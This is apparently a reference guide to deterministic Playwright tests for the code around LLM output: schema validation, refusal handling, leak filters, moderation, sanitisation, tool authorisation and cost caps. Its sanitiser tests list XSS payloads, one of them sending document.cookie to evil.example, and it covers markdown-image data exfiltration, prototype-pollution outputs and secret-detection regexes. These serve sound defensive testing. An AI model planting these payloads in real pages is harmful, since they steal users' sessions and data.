# Guardrail Checks

Deterministic tests on the code between the model and the world. None of these need a live model call - feed recorded or synthetic model output and assert on the app's behaviour. That makes them fast, free, and suitable for every PR.

All snippets use Playwright Test (`@playwright/test`) and import the app functions under test from `./harness` - replace that import with your app's module. Placeholder values (`valid`, `text`, sessions, prompts) are marked inline.

## 1. Schema conformance

Every model output crossing a trust boundary parses against a schema, and every way it can fail is a tested case.

````ts
import { test, expect } from '@playwright/test';
import { z } from 'zod';
import { handleModelOutput } from './harness'; // synthetic harness - replace with your app's module

const Result = z.object({
  action: z.enum(['refund', 'escalate', 'close']),
  orderId: z.string().regex(/^ORD-\d{6}$/),
  amount: z.number().positive().max(10_000),
  reason: z.string().min(10).max(500),
}).strict(); // reject unknown keys - the default strips them silently and still succeeds

// Placeholder valid output - replace with your feature's real contract shape.
const valid = { action: 'refund', orderId: 'ORD-123456', amount: 100, reason: 'a valid reason' };

test('accepts valid output', () => {
  expect(Result.safeParse(valid).success).toBe(true);
});

const REJECT_CASES: Array<[string, unknown]> = [
  ['truncated json', '{"action":"refund","orderId":"ORD-1'],
  ['prose around json', 'Sure! Here you go:\n```json\n{...}\n```'],
  ['unknown action', { ...valid, action: 'delete_account' }],
  ['negative amount', { ...valid, amount: -500 }],
  ['amount over cap', { ...valid, amount: 999_999 }],
  ['extra field', { ...valid, admin: true }],
  ['__proto__ key in parsed output', JSON.parse('{"action":"refund","orderId":"ORD-123456","amount":100,"reason":"a valid reason","__proto__":{"admin":true}}')],
  ['wrong type', { ...valid, amount: '500' }],
  ['null where string required', { ...valid, reason: null }],
];

for (const [label, output] of REJECT_CASES) {
  test(`rejects ${label} and takes no action`, async () => {
    const effect = await handleModelOutput(output);
    expect(effect.performed).toBe(false);
    expect(effect.error).toMatch(/invalid model output/i);
  });
}
````

Two details in that table are easy to get wrong, both verified by running them (zod 4.6.7):

- **Extra fields are stripped by default, not rejected.** `z.object()` without `.strict()` returns `success: true` and silently drops unknown keys; the schema above uses `.strict()`, so an extra field is a rejection (`Unrecognized key`). Decide deliberately between strip and reject — silent stripping can hide a manipulation.
- **The `__proto__` case must be built with `JSON.parse` of raw text.** In an object literal, `{ ...valid, __proto__: { admin: true } }` sets the prototype and creates no own property (`Object.keys` is unchanged), so that form tests nothing. Parsed JSON does create an own `__proto__` key — the shape hostile model output actually arrives in — and `.strict()` rejects it (`Unrecognized key: "__proto__"`).

Two assertions on every rejection: it was rejected, **and no side effect occurred**. The second is the one that matters - a rejection that still wrote a row is not a guardrail.

The `amount over cap` case is worth its own note: a schema bound is a business control. `max(10_000)` in the schema is a real limit; the same limit written in the prompt is not.

## 2. Refusal handling

When the model refuses, the app must recognise it as a refusal rather than treating the refusal text as content:

```ts
import { test, expect } from '@playwright/test';
import { summarize } from './harness'; // synthetic harness - replace with your app's module

// Placeholder input - replace with your feature's real input.
const input = 'synthetic input';

test('treats a refusal as a refusal, not as a summary', async () => {
  const res = await summarize(input, {
    modelResponse: "I can't help with that request.",
  });
  expect(res.status).toBe('refused');
  expect(res.summary).toBeNull(); // never store the refusal as the summary
});
```

The failure this catches is common and quiet: a refusal string saved to the database as a product description, a ticket summary, or an email body.

## 3. PII and secret leakage

```ts
import { test, expect } from '@playwright/test';
import { renderModelOutput } from './harness'; // synthetic harness - replace with your app's module

const FORBIDDEN = [
  /\b\d{3}-\d{2}-\d{4}\b/, // SSN shape
  /\b(?:\d[ -]*?){13,16}\b/, // card shape
  /\bsk-[A-Za-z0-9]{20,}/, // API key shape
  /-----BEGIN [A-Z ]*PRIVATE KEY-----/,
];

test('blocks output containing forbidden patterns', async () => {
  const res = await renderModelOutput('Your card 4111 1111 1111 1111 was charged.');
  expect(res.blocked).toBe(true);
  expect(res.userMessage).not.toContain('4111');
});

test('does not block a legitimate reference to card data', async () => {
  const res = await renderModelOutput('Your card ending 1111 was charged.');
  expect(res.blocked).toBe(false);
});
```

Also test the inverse - that a legitimate output containing a _reference_ to card data (`card ending 1111`) is not blocked. A filter with false positives gets switched off, and then there is no filter.

## 4. Moderation

Test that it is called, that its verdict is honoured, and - most importantly - its failure mode:

```ts
import { test, expect } from '@playwright/test';
import { publishModelOutput } from './harness'; // synthetic harness - replace with your app's module

// Placeholder text - replace with your feature's real output.
const text = 'synthetic model output';

test('fails closed when moderation times out', async () => {
  // Inject the failing dependency instead of mocking a module.
  const moderation = async (): Promise<string> => {
    throw new Error('ETIMEDOUT');
  };
  const res = await publishModelOutput(text, { moderation });
  expect(res.published).toBe(false); // must not fail open
  expect(res.reason).toBe('moderation_unavailable');
});
```

Fail-open moderation is the default outcome of a naive `try/catch`, and it is indistinguishable from having no moderation on exactly the day the provider has an outage.

## 5. Output rendering

Model output rendered as HTML or markdown is an untrusted-input sink like any other:

```ts
import { test, expect } from '@playwright/test';
import { renderAssistantMessage } from './harness'; // synthetic harness - replace with your app's module

const PAYLOADS = [
  '<script>alert(1)</script>',
  '<img src=x onerror="alert(1)">',
  '[click](javascript:alert(1))',
  '<a href="data:text/html,<script>alert(1)</script>">x</a>',
  '<iframe src="//evil.example"></iframe>',
  '<div onmouseover="fetch(`//evil.example?c=${document.cookie}`)">hover</div>',
];

for (const payload of PAYLOADS) {
  test(`sanitises ${payload}`, () => {
    const html = renderAssistantMessage(payload);
    expect(html).not.toMatch(/<script|onerror=|onmouseover=|javascript:|<iframe/i);
  });
}
```

Also check what a markdown image or link can do: a model-emitted `![](https://evil.example/log?data=...)` is a data-exfiltration channel that renders silently. If the UI loads remote images from model output, that is a finding on its own.

## 6. Tool-call authorisation

The most important section. Authorisation belongs in the handler, keyed to the _caller's_ identity - never to what the model asked for.

```ts
import { test, expect } from '@playwright/test';
import { audit, executeToolCall } from './harness'; // synthetic harness - replace with your app's module

// Placeholder sessions - replace with your feature's real session shape.
const session = { userId: 'user-1', tenantId: 'tenant-a' };
const readOnlySession = { ...session, readOnly: true };

test('rejects a tool call for a resource the user cannot access', async () => {
  const res = await executeToolCall(
    { name: 'get_order', args: { orderId: 'ORD-999999' } }, // belongs to another tenant
    session,
  );
  expect(res.status).toBe('forbidden');
  expect(res.data).toBeUndefined();
  expect(audit.last()).toMatchObject({ event: 'tool_call_denied', userId: 'user-1' });
});

test('rejects a mutating tool call in a read-only session', async () => {
  const res = await executeToolCall(
    { name: 'issue_refund', args: { amount: 100 } },
    readOnlySession,
  );
  expect(res.status).toBe('forbidden');
});

test('caps the amount a tool can act on regardless of what the model asked', async () => {
  const res = await executeToolCall({ name: 'issue_refund', args: { amount: 1_000_000 } }, session);
  expect(res.status).toBe('rejected');
});
```

The test that reveals the design flaw: **give the model a tool call it should not be allowed to make, and see whether the handler stops it.** If the only thing preventing it is the model choosing not to, there is no control.

## 7. Resource limits

```ts
import { test, expect } from '@playwright/test';
import { runAgent } from './harness'; // synthetic harness - replace with your app's module

// Placeholder prompts - replace with your feature's real prompts.
const promptThatLoopsForever = 'synthetic looping prompt';
const expensivePrompt = 'synthetic expensive prompt';

test('terminates an agent loop at the step cap', async () => {
  const run = await runAgent(promptThatLoopsForever, { maxSteps: 10 });
  expect(run.steps).toBeLessThanOrEqual(10);
  expect(run.status).toBe('step_limit_reached');
});

test('stops at the cost cap', async () => {
  const run = await runAgent(expensivePrompt, { maxCostUsd: 0.5 });
  expect(run.costUsd).toBeLessThanOrEqual(0.5);
});
```

Caps to have and to test: input tokens, output tokens, tool calls per run, agent steps, wall-clock time, cost per run, and requests per user per window. An injection that induces an unbounded loop turns into a bill, and unbounded loops happen without any attacker at all.

## 8. Fail-closed inventory

Go through every guardrail and record what happens when it cannot run:

| Guardrail          | Fails to           | Correct behaviour                                 |
| ------------------ | ------------------ | ------------------------------------------------- |
| Schema validation  | parse error        | no action, error surfaced                         |
| Moderation         | timeout / 5xx      | do not publish                                    |
| PII filter         | regex engine error | do not publish                                    |
| Tool authorisation | authz service down | deny                                              |
| Retrieval          | index unavailable  | answer without sources, and say so - never invent |
| Rate limiter       | store unavailable  | deny or degrade, never unlimited                  |

Each row needs a test. "Fails open" written in this table is a finding, not a note.

## 9. Logging and replay

```ts
import { test, expect } from '@playwright/test';
import { audit, handleModelOutput } from './harness'; // synthetic harness - replace with your app's module

// Placeholder malformed output.
const malformed = '{"action":';

test('records enough to replay a blocked interaction', async () => {
  await handleModelOutput(malformed);
  const entry = audit.last();
  expect(entry).toMatchObject({ event: 'output_rejected', reason: expect.any(String) });
  expect(entry.promptHash).toBeDefined();
  expect(entry.rawOutput).toBeUndefined(); // do not log raw output containing user data
});
```

Enough to investigate, not enough to become the leak. Log the prompt hash, the model, the rejection reason and a truncated redacted excerpt - not the full raw output, which may contain the exact data the filter just blocked.

## Coverage table for the report

| Control            | Exists          | Tested | Fails closed                   |
| ------------------ | --------------- | ------ | ------------------------------ |
| Output schema      | yes             | yes    | yes                            |
| Refusal handling   | yes             | **no** | n/a                            |
| PII filter         | yes             | yes    | yes                            |
| Moderation         | yes             | yes    | **no - fails open on timeout** |
| HTML sanitisation  | yes             | yes    | yes                            |
| Tool authorisation | **prompt only** | no     | **no**                         |
| Step / cost caps   | no              | no     | no                             |

Two rows here are findings before a single adversarial case is run: prompt-only tool authorisation, and moderation that fails open. That table is usually the most valuable artifact this skill produces.
